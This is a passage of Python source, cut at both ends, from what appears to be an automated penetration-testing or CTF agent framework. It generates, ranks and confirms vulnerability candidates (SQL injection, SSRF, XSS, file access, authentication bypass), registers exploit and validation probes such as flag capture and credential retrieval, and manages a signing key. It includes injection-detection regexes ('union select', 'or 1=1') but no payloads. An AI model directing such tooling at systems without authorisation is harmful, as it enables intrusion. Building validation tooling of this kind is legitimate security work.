            evidence_refs=[item.id], confidence=_conf,
            validation_candidates=_approved_classes("web_authorization"),
            priority=_priority_for(_conf),
        )
    # ── P6-LFI: structural path — file/path parameters stay visible ──
    # A query parameter typed filename/traversal (e.g. "/view?file=readme.txt")
    # creates a file-access candidate even when the path is not in the
    # keyword whitelist. Same rationale as the P6-B object-ref path: the
    # deterministic hypothesis layer must see the surface the application
    # itself exposed. Never proof — only a candidate awaiting validation.
    _params = _facts.get("parameters") or []
    _file_params = [p for p in _params
                    if p.get("semantic_type") in ("filename", "traversal")]
    _signals = set(_facts.get("signals") or [])
    if _file_params and ("injection_candidate" in _signals
                         or "traversal_signal" in _signals):
        _ends = _facts.get("endpoints") or []
        _pname = _file_params[0]["name"]
        _ep = next((e for e in _ends if f"{_pname}=" in e.get("path", "")), None)
        _ppath = _ep.get("path") if _ep else None
        if _ppath:
            _host = _asset_hostport(item.target or text, fallback_target)
            _url = (f"http://{_host}/" + _ppath.lstrip("/"))
            _conf = _BASE_CONFIDENCE.get("web_file_access", 0.50)
            if any(k in text for k in ("found", "identified", "discovered",
                                       "exists", "returned status", "200")):
                _conf += 0.1
            _n_src = len(getattr(item, "sources", None) or [item.source_tool])
            _conf += 0.15 * (_n_src - 1)
            _conf = min(0.9, round(_conf, 2))
            counter[0] += 1
            return PotentialFinding(
                id=f"pf{counter[0]}", category="web_file_access", target=_url,
                evidence_refs=[item.id], confidence=_conf,
                validation_candidates=_approved_classes("web_file_access"),
                priority=_priority_for(_conf),
            )
    # ── Stage 2 (reasoning study §11/§14): target-bound hypothesis rules ──
    # A bound observation whose parameter requests a REMOTE RESOURCE is an
    # SSRF hypothesis on that endpoint; reflection phrasing on a bound
    # endpoint is an XSS hypothesis. Structure decides WHERE; wording only
    # decides WHAT — never the reverse.
    if _bound_ep:
        _b_host = _asset_hostport(item.target or text, fallback_target)
        _b_path = _bound_ep.split("?")[0].lstrip("/")
        from app.nexus.surface_tracker import classify_surface as _cs
        _b_cls, _ = _cs(_b_path)
        if _bound_param and _FETCH_PARAM_RE.match(_bound_param) \
                and _b_cls != "asset":
            counter[0] += 1
            return PotentialFinding(
                id=f"pf{counter[0]}", category="ssrf",
                target=f"http://{_b_host}/{_b_path}?{_bound_param}=",
                evidence_refs=[item.id],
                confidence=_BASE_CONFIDENCE.get("ssrf", 0.55),
                validation_candidates=_approved_classes("ssrf"),
                priority=_priority_for(_BASE_CONFIDENCE.get("ssrf", 0.55)),
            )
        if re.search(r"\bxss\b|\breflect\w*\b", text, re.I) \
                and _bound_param and _b_cls != "asset":
            counter[0] += 1
            return PotentialFinding(
                id=f"pf{counter[0]}", category="xss",
                target=f"http://{_b_host}/{_b_path}?{_bound_param}=",
                evidence_refs=[item.id],
                confidence=_BASE_CONFIDENCE.get("xss", 0.50),
                validation_candidates=_approved_classes("xss"),
                priority=_priority_for(_BASE_CONFIDENCE.get("xss", 0.50)),
            )

    # ── P9: surface-bound candidates — an endpoint fact for a path the
    # keyword whitelist does not know (e.g. "/rest/products/search",
    # "/ftp", "/robots.txt") must still become a candidate. The surface is
    # classified generically (api/file/auth/data/config/regular); its value
    # class picks the hypothesis category and its priority is boosted when
    # the surface is still untested. Never proof — only a candidate awaiting
    # the same deterministic validation pipeline.
    _em = re.search(r"endpoint\s+'([^']+)' found in .* output", text)
    _ep_path = _em.group(1) if _em else None
    if _ep_path and not _ENDPOINT_RE.search(_ep_path):
        _host = _asset_hostport(item.target or text, fallback_target)
        _n_src = len(getattr(item, "sources", None) or [item.source_tool])
        return _surface_candidate(state, _host, _ep_path, text, item.id,
                                  item.source_tool, _n_src, counter)
    # ── Stage 1/2 (reasoning study §10): the STRUCTURED request binding is
    # authoritative for target selection. Free-text path mentions are only
    # a fallback for legacy/unbound items — prose must never re-bind a fact
    # to an unrelated whitelisted path. A ROOT binding ("/", i.e. "this was
    # seen while browsing the homepage") does not override a SPECIFIC
    # endpoint mentioned in the very same fact.
    if _bound_ep and _bound_ep != "/":
        path = _bound_ep + (f"?{_bound_param}=" if _bound_param else "")
    else:
        m = _ENDPOINT_RE.search(text)
        path = m.group(1) if m else None
        if path is None:
            _pq = _PATH_QUERY_RE.search(text)
            if _pq:
                path = _pq.group(1)
        if path is None and (getattr(item, "request_url", "") or ""):
            from app.nexus.evidence import parse_request_binding as _prb
            path = _prb(item.request_url)[0] or None
    category = _category_of(text, path)
    # Stage 2 disambiguation 1: artifact wording ("credential database …")
    # on a file-classified surface is FILE ACCESS — "database" alone must
    # not mislabel it as injectable; explicit injection language still wins.
    if category == "sql_injection" and path \
            and not re.search(r"\binject", text, re.I):
        from app.nexus.surface_tracker import classify_surface as _csf
        try:
            _p_only = path.split("?")[0].lstrip("/")
            if _csf(_p_only)[0] == "file" or re.search(
                    r"\.(sql|bak|zip|dump|tar|gz|tgz|db|sqlite)([?#]|$)",
                    _p_only, re.I):
                category = "web_file_access"
        except Exception:
            pass
    # Stage 2 disambiguation 2: a bare '.sql/.bak/.dump' EXTENSION token in
    # prose names an artifact — without injection/error/syntax language it
    # can never carry the sql_injection class by itself.
    if category == "sql_injection" and re.search(
            r"\.(?:sql|bak|dump|sqlite)\b", text, re.I) and not re.search(
            r"(inject|\berror\b|syntax|union\s+select|\bor\s+1\s*=\s*1\b)",
            text, re.I):
        category = "web_file_access" if path else "web_configuration"
    # Stage 2 post-smoke (A9 live-run finding): STRUCTURE overrides wording
    # for non-endpoints. A bound FILE path (backup.sql, robots.txt, dumps,
    # documents…) can contain injection-looking CONTENT ("insert into…",
    # "sql injection output"); that can never make the FILE itself an
    # injectable endpoint.
    if category == "sql_injection" and path:
        _np = path.split("?")[0].lower()
        if re.search(
                r"\.(sql|bak|zip|dump|tar|gz|tgz|db|sqlite|txt|json|xml|"
                r"log|csv|md|yaml|yml)$", _np) \
                or _np.endswith("/robots.txt"):
            category = "web_file_access"
    # Stage 2 post-smoke (A9 live-run finding): an UNBOUND fact that names
    # NO endpoint must not mint an attack-class hypothesis on the mission
    # root unless its wording is explicitly positive-injection grade —
    # this was the residual root-collapsed sql_injection noise source.
    if category in ("sql_injection", "ssrf", "xss") and not path:
        _bound_seen = bool(getattr(item, "request_url", "")
                           or getattr(item, "cells", []))
        if not _bound_seen and not re.search(
                r"(inject|\breflect\w*|\bssrf\b).{0,48}"
                r"(error|syntax|vulnerab|confirmed|unencoded|succeed)",
                text, re.I):
            _drop("unbound_no_injection_grade",
                  surface=(getattr(item, "endpoint", "") or ""),
                  candidate=category)
            return None
    if not category:
        _drop("no_category_match", surface=(getattr(item, "endpoint", "") or ""))
        return None
    if path:
        if re.match(r"^/?(?:\d{1,3}\.){3}\d{1,3}(?::\d+)?/?$", path):
            path = "/"
        host = _asset_hostport(item.target or text, fallback_target)
        target = f"http://{host}/{path.lstrip('/')}"
    else:
        target = item.target or _asset_hostport(text, fallback_target) or fallback_target
    conf = _BASE_CONFIDENCE.get(category, 0.4)
    if path and (
        "found" in text or "identified" in text or "discovered" in text
        or "exists" in text or "returned status" in text
        or "status: 200" in text or re.search(r"\(200\)", text)
    ):
        conf += 0.1
    n_src = len(getattr(item, "sources", None) or [item.source_tool])
    conf += 0.15 * (n_src - 1)
    if _SQL_RE.search(text) and "inject" in text:
        conf += 0.1
    conf = min(0.9, round(conf, 2))
    counter[0] += 1

    from app.nexus.evidence_classifier import (
        classify_semantic_evidence,
        SEMANTIC_ATTACK_SURFACE,
        SEMANTIC_SECURITY_SIGNAL,
        SEMANTIC_BENIGN_OBSERVATION,
    )
    sem_cls = classify_semantic_evidence(text, path or target)
    # Expected auth enforcement (401/403) and missing headers are never vulnerability candidates,
    # UNLESS it is on a privileged/administrative surface (/admin, /secret, etc.) which represents an auth target.
    _is_priv_surface = bool(path and any(k in path.lower() for k in ("admin", "secret", "internal", "hidden", "auth")))
    if not _is_priv_surface and re.search(r"\b(?:401|403)\b|missing (?:authorization|bearer|token)\b|unauthorized.*401", text, re.I):
        _drop("auth_enforcement_not_vulnerability", surface=(path or getattr(item, "endpoint", "") or ""), candidate=category)
        return None
    if re.search(r"missing (?:permissions-policy|content-security-policy|csp|x-frame-options|strict-transport-security|hsts|referrer-policy|x-content-type-options)\b", text, re.I):
        _drop("missing_header_not_vulnerability", surface=(path or getattr(item, "endpoint", "") or ""), candidate=category)
        return None

    # Documentation paths are never vulnerability candidates across any category
    from app.nexus.surface_tracker import is_doc_path
    if path and (is_doc_path(path) or any(path.startswith(p) for p in _UNRELATED_STATIC_PATHS)):
        _drop("doc_path_not_vulnerability", surface=path, candidate=category)
        return None

    # Injection & configuration candidate suppression on default pages, doc paths, and error responses
    if category == "sql_injection":
        if getattr(item, "is_default_server_page", False) or "apache2 ubuntu default page" in text.lower() or "welcome to nginx" in text.lower():
            _drop("default_page_not_injectable", surface=(path or ""), candidate=category)
            return None
        st_code = getattr(item, "http_status", 200)
        if st_code in (404, 400, 403, 405, 410, 500, 502, 503):
            _drop("error_status_not_injectable", surface=(path or ""), candidate=category)
            return None

    _has_bound_ep = bool(_bound_ep and _bound_ep != "/" and (
        _bound_param
        or any(k in _bound_ep.lower() for k in ("backup", "admin", "secret", "auth", "login", "search", "api", "rest"))
    ))
    if category in ("web_configuration", "web_authentication", "web_authorization") and sem_cls == SEMANTIC_BENIGN_OBSERVATION and not _has_bound_ep:
        _drop("semantic_evidence_not_vulnerability", surface=(path or getattr(item, "endpoint", "") or ""), candidate=category)
        return None

    from app.nexus.root_cause import compute_root_cause_fingerprint
    from app.nexus.validation_controller import evaluate_candidate_readiness
    rc_fp = compute_root_cause_fingerprint(category, text, target)

    pf = PotentialFinding(
        id=f"pf{counter[0]}",
        category=category,
        target=target,
        evidence_refs=[item.id],
        confidence=conf,
        validation_candidates=_approved_classes(category),
        priority=_priority_for(conf),
        root_cause_fingerprint=rc_fp,
        semantic_classification=sem_cls,
    )
    if state is not None:
        evaluate_candidate_readiness(state, pf)
    return pf


def generate_validation_candidates(state: MissionState) -> List[PotentialFinding]:
    """Deterministically create/refresh potential findings from evidence."""
    items: List[EvidenceItem] = list(getattr(state, "evidence_items", []) or [])
    fallback = state.target or "127.0.0.1"
    counter = [0]
    merged: Dict[Tuple[str, str], PotentialFinding] = {}
    app_facts = getattr(state, "application_facts", None) or {}

    for item in items:
        cand = _candidate_from_item(item, fallback, counter, app_facts=app_facts,
                                    state=state)
        if cand is None:
            continue
        # Phase 7 fix: canonical identity — URL spelling variants (trailing
        # slash, double slash, bare-host forms) are ONE candidate so the
        # per-candidate budget cannot be split across aliases of the same
        # real target.
        from app.nexus.validation_control import canonical_target as _canon_t
        key = (cand.category, _canon_t(cand.target))
        cand.target = key[1]
        # P8: abandoned candidates are never resurrected by regeneration —
        # their evidence stays recorded in state.findings/report, but the
        # deterministic chain must not re-open them.
        from app.nexus.validation_control import candidate_abandoned
        if candidate_abandoned(state, cand):
            continue
        prev = merged.get(key)
        if prev is None:
            merged[key] = cand
            continue
        for r in cand.evidence_refs:
            if r not in prev.evidence_refs:
                prev.evidence_refs.append(r)
        prev.confidence = max(prev.confidence, cand.confidence)
        prev.priority = _priority_for(prev.confidence)

    # ── P9: surface-bound candidates from structured application facts ──
    # Every endpoint the deterministic extractor saw (links/forms/robots
    # directives/header hints/scanner results) becomes a candidate when its
    # surface is not already covered by an evidence-derived candidate. This
    # keeps the surface registry and the candidate list consistent even when
    # the LLM observer did not phrase an endpoint fact for the path.
    _item_targets = {i.id: (i.target or "") for i in items}
    seen_keys = set(merged.keys())
    for rid, facts in app_facts.items():
        for ep in (facts.get("endpoints") or []):
            p = ep.get("path") if isinstance(ep, dict) else str(ep)
            if not p:
                continue
            p = p.split("#", 1)[0]
            from app.nexus.benchmark import is_benchmark_mode, is_benchmark_metadata_endpoint
            if is_benchmark_mode(state) and (is_benchmark_metadata_endpoint(p) or is_benchmark_metadata_endpoint(f"/{p.lstrip('/')}")):
                continue
            _hk = _asset_hostport(_item_targets.get(rid, ""), fallback)
            cand = _surface_candidate(state, _hk, p, f"endpoint '{p}' found",
                                      rid, ep.get("source_tool", "") if isinstance(ep, dict) else "",
                                      max(1, len((facts.get("links") or []) if isinstance(facts, dict) else []) + 1),
                                      counter)
            if cand is None:
                continue
            from app.nexus.validation_control import canonical_target as _canon
            key = (cand.category, _canon(cand.target))
            cand.target = key[1]
            from app.nexus.validation_control import candidate_abandoned
            if candidate_abandoned(state, cand) or key in seen_keys:
                continue
            seen_keys.add(key)
            merged[key] = cand

    # ── Phase 7 fix (area 3): auth surfaces become authentication candidates
    # deterministically ──
    # Benchmark evidence: ``[auth|untested|prio 1.24] /login`` sat in the
    # registry while the reflection loop ignored it for its remaining cycles,
    # because candidate generation only read EVIDENCE items and application
    # facts — never the surface registry. An untested/undecided auth surface
    # now ALWAYS produces a web_authentication candidate on the same host, so
    # the deterministic validation chain (not the LLM) guarantees an obvious
    # login surface cannot be silently dropped. Terminal/exhausted surfaces
    # and already-covered targets are skipped; confidence stays below proof.
    _fallback_host = _asset_hostport(state.target or "", fallback)
    from app.nexus.surface_tracker import (
        get_surface as _get_surface,
        surface_is_exhausted as _surf_exhausted,
    )
    for _skey, _surf in (getattr(state, "surfaces", None) or {}).items():
        if (_surf.get("value_class") or "") != "auth":
            continue
        if _surf.get("status") in ("CONFIRMED", "REFUTED", "ABANDONED"):
            continue
        if _surf_exhausted(state, _surf.get("path", ""), _surf.get("host", "")):
            continue
        _sp = (_surf.get("path") or "").lstrip("/")
        if not _sp:
            continue
        from app.nexus.benchmark import is_benchmark_mode, is_benchmark_metadata_endpoint
        if is_benchmark_mode(state) and (is_benchmark_metadata_endpoint(_sp) or is_benchmark_metadata_endpoint(f"/{_sp}")):
            continue
        cand = _surface_candidate(
            state, _surf.get("host") or _fallback_host, _sp,
            f"authentication surface '{_sp}' discovered",
            (_surf.get("evidence_refs") or [_skey])[0],
            _surf.get("discovered_by", ""),
            max(1, len(_surf.get("evidence_refs") or []) + len(_surf.get("evidence_item_refs") or [])),
            counter)
        if cand is None:
            continue
        key = (cand.category, cand.target)
        from app.nexus.validation_control import canonical_target as _canon
        key = (cand.category, _canon(cand.target))
        from app.nexus.validation_control import candidate_abandoned
        if candidate_abandoned(state, cand) or key in seen_keys:
            continue
        seen_keys.add(key)
        merged[key] = cand

    # Synthesized vulnerability findings also become validation candidates so
    # the planner is always aware of a potential finding (§1: planner knows).
    for f in state.findings:
        if f.category != "vulnerability" or f.validation_status == "rejected":
            continue
        from app.nexus.benchmark import is_benchmark_mode, is_benchmark_metadata_endpoint
        if is_benchmark_mode(state) and is_benchmark_metadata_endpoint(f.affected_asset or ""):
            continue
        cat = ("sql_injection" if "sql" in f.title.lower()
               else "web_authentication" if "auth" in f.title.lower()
               else "web_configuration")
        from app.nexus.validation_control import candidate_key, key_abandoned
        key = (cat, candidate_key(cat, f.affected_asset or fallback).split("|", 1)[1])
        if key_abandoned(state, candidate_key(cat, f.affected_asset or fallback)):
            continue
        prev = merged.get(key)
        if prev is None:
            counter[0] += 1
            merged[key] = PotentialFinding(
                id=f"pf{counter[0]}", category=cat,
                target=f.affected_asset or fallback,
                evidence_refs=list(f.evidence_refs),
                confidence=min(0.9, max(0.5, f.confidence)),
                validation_candidates=_approved_classes(cat),
                priority=_priority_for(min(0.9, max(0.5, f.confidence))),
            )
        else:
            prev.confidence = max(prev.confidence, f.confidence)
            prev.priority = _priority_for(prev.confidence)

    # ── P6b Phase 5: decoy dampening (deterministic, never discards) ──
    # A candidate whose target repeatedly returns strong negative responses
    # (403/404/405) is de-prioritized so unexplored discovered surfaces can
    # compete. The penalty is recomputed from live candidate_decoy_hits every
    # generation, so a candidate is never permanently discarded and new
    # positive evidence can raise it again. The LLM cannot override this.
    out = list(merged.values())
    decoys = getattr(state, "candidate_decoy_hits", None) or {}
    for c in out:
        _base = c.target.split("?", 1)[0].rstrip("/")
        _hits = sum(v for k, v in decoys.items()
                    if k.split("?", 1)[0].rstrip("/") == _base)
        if _hits >= 2:
            c.confidence = max(0.3, round(c.confidence - 0.2 * min(_hits, 3), 2))
            c.priority = _priority_for(c.confidence)

    # ── P16 Fix 2: evidence-driven objective upgrades ──
    # A candidate whose target produced a retrieved sensitive artifact or a
    # recorded access-control boundary HAS stronger evidence than its base
    # score — the upgrade is evidence-derived (never an LLM claim) and lifts
    # the candidate into the validation queue. Cap keeps it below proof.
    art_paths: set = set()
    for r in getattr(state, "validation_results", None) or []:
        if r.get("type") == "artifact_retrieved" and r.get("target"):
            art_paths.add(str(r["target"]).split("?")[0].rstrip("/"))
        elif r.get("type") == "auth_bypass_confirmed" and r.get("target"):
            art_paths.add(str(r["target"]).split("?")[0].rstrip("/"))
    if art_paths:
        for c in out:
            cp = (c.target or "").split("?")[0].rstrip("/")
            if cp in art_paths and c.confidence < 0.85:
                c.confidence = min(0.85, round(c.confidence + 0.15, 2))
                c.priority = _priority_for(c.confidence)

    rank = {"high": 0, "medium": 1, "low": 2}
    out.sort(key=lambda c: (rank.get(c.priority, 3), -c.confidence, c.target))

    # ── Phase 4: objective-aware candidate signals ──
    # Filled only when a CTFObjective exists; generic missions keep the
    # 0.0 defaults and behave exactly as before.
    if getattr(state, "ctf_objective", None) is not None:
        try:
            from app.nexus.ctf_objective import (
                objective_bonus_active,
                objective_gain_for_candidate,
                objective_progress as _obj_progress,
            )
            if not objective_bonus_active(state):
                return out
            obj = state.ctf_objective
            for c in out:
                c.objective_relevance = round(min(0.6, 0.3 + (0.15 if c.category in (
                    "web_file_access", "web_authentication", "sql_injection",
                    "web_authorization") else 0.0)), 3)
                c.objective_gain = objective_gain_for_candidate(state, c)
                c.objective_progress = _obj_progress(state, obj)
        except Exception:
            pass
    from app.nexus.benchmark import is_benchmark_mode, is_benchmark_metadata_endpoint
    if is_benchmark_mode(state):
        out = [c for c in out if not is_benchmark_metadata_endpoint(c.target or "")]
    return out


def update_potential_findings(state: MissionState) -> None:
    """Refresh ``state.potential_findings`` from current evidence.

    ARCHITECTURE (RULE 5): every PotentialFinding is also emitted as a
    typed Hypothesis on ``state.hypotheses_v2`` so the runtime trace
    and benchmark diagnostics observe the explicit hypothesis lifecycle
    (OPEN -> TESTING -> VALIDATED) — not the opaque
    ``potential_findings`` proxy.
    """
    generated = generate_validation_candidates(state)
    from app.nexus.benchmark import is_benchmark_mode, is_benchmark_metadata_endpoint
    if is_benchmark_mode(state):
        generated = [pf for pf in generated if not is_benchmark_metadata_endpoint(pf.target or "")]

    existing_pfs = {f"{pf.category}|{pf.target}": pf for pf in (getattr(state, "potential_findings", []) or [])}
    if not generated and existing_pfs:
        # Preserve active existing candidates if generation produced nothing (filter out abandoned)
        from app.nexus.validation_control import candidate_abandoned
        state.potential_findings = [pf for pf in existing_pfs.values() if not candidate_abandoned(state, pf)]
        return
    else:
        merged_candidates = []
        seen = set()
        for g in generated:
            k = f"{g.category}|{g.target}"
            seen.add(k)
            if k in existing_pfs:
                old = existing_pfs[k]
                if getattr(old, "validation_state", None):
                    object.__setattr__(g, "validation_state", old.validation_state)
                if getattr(old, "retry_count", 0):
                    g.retry_count = old.retry_count
                if getattr(old, "proposed_validator", None):
                    g.proposed_validator = old.proposed_validator
                if getattr(old, "last_validation_attempt", None):
                    g.last_validation_attempt = old.last_validation_attempt
            merged_candidates.append(g)
        # Retain any active existing candidate in VALIDATION_READY / TESTING / CONFIRMED
        for k, old in existing_pfs.items():
            if k not in seen and getattr(old, "validation_state", "") in ("VALIDATION_READY", "TESTING", "CONFIRMED"):
                merged_candidates.append(old)
        state.potential_findings = merged_candidates
    # Mirror the live candidates into a typed Hypothesis list so the
    # benchmark diagnostics and plateau guard see the explicit lifecycle.
    hyps = getattr(state, "hypotheses_v2", None)
    if hyps is None:
        hyps = []
        state.hypotheses_v2 = hyps
    live_keys = set()
    import time as _t
    for pf in state.potential_findings:
        _key = f"{pf.category}|{pf.target}"
        if _key in live_keys:
            continue
        live_keys.add(_key)
        # Reuse an existing hypothesis with the same key if present.
        existing = next((h for h in hyps
                         if h.get("category") == pf.category
                         and h.get("target") == pf.target), None)
        if existing is None:
            from app.nexus.models import Hypothesis
            hyps.append(Hypothesis(
                id=f"h{len(hyps) + 1}",
                target=pf.target,
                category=pf.category,
                rationale=f"candidate from evidence {pf.evidence_refs}",
                source_evidence_refs=list(pf.evidence_refs),
                evidence_refs=list(pf.evidence_refs),
                required_evidence=(f"validator CONFIRMED on {pf.target}"),
                validation_strategy="(see validation.py: next_validation_step)",
                confidence=float(pf.confidence),
                hypothesis_status="open",
                attempts=0,
                last_tested_at=0.0,
                created_at=_t.time(),
            ).model_dump())
        else:
            # Refresh evidence refs and confidence; status stays where
            # the previous lifecycle left it (e.g. CLOSED).
            existing["source_evidence_refs"] = list(
                set(existing.get("source_evidence_refs", []) or [])
                | set(pf.evidence_refs))
            existing["evidence_refs"] = list(
                set(existing.get("evidence_refs", []) or [])
                | set(pf.evidence_refs))
            existing["confidence"] = max(float(existing.get("confidence", 0.0) or 0.0),
                                        float(pf.confidence))
    if is_benchmark_mode(state):
        hyps = [h for h in hyps if not is_benchmark_metadata_endpoint(h.get("target", ""))]
        state.hypotheses_v2 = hyps


# ── Objective phase transitions (P4-C.1 / P4-C.2) ─────────────────────────────

def confirmed_vulnerability(state: MissionState) -> Optional[Finding]:
    """The first CONFIRMED vulnerability finding, if any.

    P4-C hardening + RULE 3 / RULE 13 (architectural rules): confirmation
    requires BOTH positive proof-grade evidence bound to the finding AND
    validator provenance. Never inferred from wording alone, LLM
    confidence, CVE mentions, banners, "confirmed" text without positive
    context, or tool exit codes. Multi-tool agreement is NOT proof.

    A finding is confirmed only when ALL hold:
      * validation_status == "confirmed" (synthesis) and category == "vulnerability"
      * at least one of its OWN evidence facts (resolved through
        evidence_refs/sources) is proof-grade:
          - contains a benchmark flag token, or
          - contains an explicit positive exploit/validation phrase AND no
            negation (e.g. "no known cve was confirmed by nmap" is NOT proof)
      * the finding OR at least one of its bound evidence items carries
        a non-empty ``validator_id`` (RULE 3 validator provenance).
    """
    from app.nexus.synthesis import NEVER_AUTO_CONFIRM_CATEGORIES
    for f in state.findings:
        if f.validation_status != "confirmed":
            continue
        if f.category != "vulnerability" and f.category in NEVER_AUTO_CONFIRM_CATEGORIES:
            continue
        if not _finding_has_proof_grade_evidence(f, state):
            continue
        if not _finding_has_validator_provenance(f, state):
            continue
        return f
    return None


def _finding_has_validator_provenance(f: Finding,
                                       state: MissionState) -> bool:
    """RULE 3 / RULE 13: a CONFIRMED finding must reference a validator
    result either directly (f.validator_id) or through one of its
    bound evidence items."""
    if getattr(f, "validator_id", ""):
        return True
    by_id = {str(i.id): i for i in (getattr(state, "evidence_items", None) or [])}
    for _r in getattr(f, "evidence_refs", []) or []:
        it = by_id.get(str(_r))
        if it is not None and getattr(it, "validator_id", ""):
            return True
    return False


# Validator identity registry. The planner only invokes validators whose
# id is registered here; the synthesis layer only promotes a finding
# when the bound evidence has one of these ids (or a proof-grade flag
# from the legacy path). Generic AI-claim "confirmed" never satisfies
# RULE 3.
VALIDATOR_REGISTRY: Dict[str, Dict[str, str]] = {
    "flag_capture":             {"kind": "exploit", "label": "Flag capture validator"},
    "auth_bypass_probe":        {"kind": "validation", "label": "Auth bypass differential probe"},
    "sqli_error_oracle":        {"kind": "exploit", "label": "SQL injection error oracle"},
    "sqli_error_probe":         {"kind": "exploit", "label": "SQL injection error probe"},
    "xss_reflection":           {"kind": "exploit", "label": "XSS reflection canary"},
    "ssrf_self_reference":      {"kind": "exploit", "label": "SSRF self-reference probe"},
    "cred_retrieval":           {"kind": "exploit", "label": "Canonical credential retrieval"},
    "answer_retrieval":         {"kind": "exploit", "label": "Canonical answer retrieval"},
    "sensitive_exposure_probe": {"kind": "validation", "label": "Sensitive data / directory exposure probe"},
    "path_traversal_probe":     {"kind": "validation", "label": "File traversal probe"},
    "misconfig_probe":          {"kind": "validation", "label": "Security misconfiguration probe"},
    "idor_probe":               {"kind": "validation", "label": "IDOR broken object level access probe"},
    "redirect_probe":           {"kind": "validation", "label": "Unvalidated redirect probe"},
    "jwt_probe":                {"kind": "validation", "label": "JWT cryptographic and signature probe"},
    "business_logic_probe":    {"kind": "validation", "label": "Business logic and eCommerce tampering probe"},
    "nosql_probe":             {"kind": "validation", "label": "NoSQL operator and clause injection probe"},
    "csrf_probe":              {"kind": "validation", "label": "Cross-site request forgery and origin header probe"},
    "vulnerable_component_probe": {"kind": "validation", "label": "Vulnerable component and supply chain dependency probe"},
    "crypto_storage_probe":    {"kind": "validation", "label": "Cryptographic issues, key exchange and coupon storage probe"},
    "file_integrity_probe":    {"kind": "validation", "label": "File integrity, document security and upload validation probe"},
}

# Canonical mapping of vulnerability categories to registered validator IDs
CATEGORY_TO_VALIDATOR_MAP: Dict[str, str] = {
    "web_authentication": "auth_bypass_probe",
    "jwt": "jwt_probe",
    "jwt_token_security": "jwt_probe",
    "sql_injection": "sqli_error_oracle",
    "nosql": "nosql_probe",
    "nosql_injection": "nosql_probe",
    "csrf": "csrf_probe",
    "cross_site_request_forgery": "csrf_probe",
    "vulnerable_components": "vulnerable_component_probe",
    "supply_chain": "vulnerable_component_probe",
    "xss": "xss_reflection",
    "ssrf": "ssrf_self_reference",
    "cryptographic_issues": "crypto_storage_probe",
    "crypto": "crypto_storage_probe",
    "file_integrity": "file_integrity_probe",
    "upload_validation": "file_integrity_probe",
    "document_security": "file_integrity_probe",
    "flag_capture": "flag_capture",
    "sensitive_data_exposure": "sensitive_exposure_probe",
    "information_disclosure": "sensitive_exposure_probe",
    "security_misconfiguration": "misconfig_probe",
    "web_file_access": "path_traversal_probe",
    "web_authorization": "idor_probe",
    "idor": "idor_probe",
    "unvalidated_redirect": "redirect_probe",
    "version_validation": "sensitive_exposure_probe",
    "service_exposure": "misconfig_probe",
    # P53: Business Logic & eCommerce Tampering
    "business_logic": "business_logic_probe",
    "ecommerce_tampering": "business_logic_probe",
    "negative_quantity": "business_logic_probe",
    "coupon_exploit": "business_logic_probe",
    "forged_feedback": "business_logic_probe",
}



def is_proof_grade_validator(validator_id: str) -> bool:
    """RULE 6: only proof-grade validators bump exploitation_score.

    Returns True for the "exploit" kind (flag capture, RCE, dump).
    Validation-class validators (auth-bypass differential) bump
    validation_score but NOT exploitation_score — the latter is a
    separate gate reserved for actual exploitation proof.
    """
    rec = VALIDATOR_REGISTRY.get(validator_id or "", {})
    return rec.get("kind") == "exploit"


def emit_validator_lifecycle_event(
    state: MissionState,
    event_type: str,
    *,
    validator_id: str,
    candidate_id: Optional[str] = None,
    target: str = "",
    validator_result_id: Optional[str] = None,
    outcome: Optional[str] = None,
    evidence_ids: Optional[List[str]] = None,
    metadata: Optional[Dict[str, Any]] = None,
) -> Dict[str, Any]:
    """Emit an immutable structured validator lifecycle event (SELECTED | DISPATCHED | STARTED | COMPLETED | OUTCOME)."""
    import uuid
    event = {
        "event_id": f"vle-{uuid.uuid4().hex[:8]}",
        "event_type": event_type,
        "timestamp": time.time(),
        "validator_id": validator_id,
        "candidate_id": candidate_id or "",
        "target": target or "",
        "validator_result_id": validator_result_id or "",
        "outcome": outcome or "",
        "evidence_ids": list(evidence_ids or []),
        "metadata": metadata or {},
    }
    events = getattr(state, "validator_lifecycle_events", None)
    if events is None:
        events = []
        state.validator_lifecycle_events = events
    events.append(event)
    return event


# Process-scoped cryptographic secret for signing validator records.
# Process-scoped cryptographic secrets and execution authorization
_PERSISTENT_KEY_FILE = Path(__file__).resolve().parent.parent.parent / "data" / ".record_signing_key"

def _get_or_create_durable_secret() -> str:
    """Retrieve durable signing key from storage or initialize one with owner-only perms."""
    env_secret = os.environ.get("AEGISCORE_RECORD_SECRET", "").strip()
    if env_secret and len(env_secret) >= 32:
        return env_secret
    try:
        if _PERSISTENT_KEY_FILE.is_file():
            stored = _PERSISTENT_KEY_FILE.read_text(encoding="utf-8").strip()
            if len(stored) >= 32:
                return stored
    except Exception:
        pass
    new_secret = secrets.token_hex(32)
    try:
        _PERSISTENT_KEY_FILE.parent.mkdir(parents=True, exist_ok=True)
        flags = os.O_WRONLY | os.O_CREAT | os.O_TRUNC
        mode = 0o600
        fd = os.open(str(_PERSISTENT_KEY_FILE), flags, mode)
        with os.fdopen(fd, "w", encoding="utf-8") as f:
            f.write(new_secret)
        return new_secret
    except Exception:
        return new_secret

_DEFAULT_RECORD_SECRET = _get_or_create_durable_secret()
_EXECUTION_AUTH_TOKEN = secrets.token_hex(32)


def get_signing_secrets() -> Tuple[str, List[str]]:
    """Retrieve active signing key and any authorized previous keys for rotation.

    Enforces safe lifecycle semantics:
    - In production (ENVIRONMENT="production", AEGISCORE_ENV="production", or NODE_ENV="production"),
      AEGISCORE_RECORD_SECRET must be explicitly configured and >= 32 characters (256-bit).
      Fails safely by raising RuntimeError if missing or ValueError if too short.
    - In non-production, if AEGISCORE_RECORD_SECRET is set, validates >= 32 chars.
      If unset, loads durable file-backed key or initializes one.
    - Key rotation: AEGISCORE_PREVIOUS_RECORD_SECRETS (comma-separated) defines
      valid previous keys during rotation grace periods.
    """
    env_str = (
        os.environ.get("ENVIRONMENT", "")
        or os.environ.get("AEGISCORE_ENV", "")
        or os.environ.get("NODE_ENV", "")
    ).lower()
    is_prod = env_str in ("production", "prod")

    secret = os.environ.get("AEGISCORE_RECORD_SECRET", "").strip()
    if is_prod:
        if not secret:
            raise RuntimeError(
                "Production configuration error: AEGISCORE_RECORD_SECRET must be explicitly "
                "configured in production to ensure record verification survives restarts across distributed workers."
            )
        if len(secret) < 32:
            raise ValueError(
                "Production configuration error: AEGISCORE_RECORD_SECRET must be at least 32 characters (256 bits)."
            )
    else:
        if not secret:
            try:
                if _PERSISTENT_KEY_FILE.is_file():
                    stored = _PERSISTENT_KEY_FILE.read_text(encoding="utf-8").strip()
                    if len(stored) >= 32:
                        secret = stored
